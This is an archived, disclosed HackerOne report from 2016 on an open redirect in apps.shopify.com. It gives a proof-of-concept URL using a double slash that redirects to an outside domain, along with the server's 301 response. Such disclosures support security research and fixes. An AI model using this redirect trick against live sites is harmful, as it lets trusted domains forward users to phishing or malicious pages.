---
title: "[apps.shopify.com] Open Redirect"
type: raw-vuln-report
source: hackerone
program: shopify
platform_id: "160047"
url: https://hackerone.com/reports/160047
state: closed
published: 2016-09-26
submitted: 2016-08-17
fetched_at: 2026-11-04
immutable: true
---

# [apps.shopify.com] Open Redirect

## Report Details
- **Report ID**: 160047
- **URL**: https://hackerone.com/reports/160047
- **State**: Closed
- **Severity**: N/A
- **Submitted**: 2016-08-17T11:48:48.641Z
- **Disclosed**: 2016-09-26T14:02:04.206Z

## Reporter
- **Username**: bobrov
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: shopify

## Vulnerability Information
**PoC**
`https://apps.shopify.com//blackfan.ru/`

**HTTP Response**
```
HTTP/1.1 301 Moved Permanently
Server: Cowboy
Date: Wed, 17 Aug 2016 11:48:27 GMT
Connection: close
Location: //blackfan.ru
```

## Attachments
No attachments
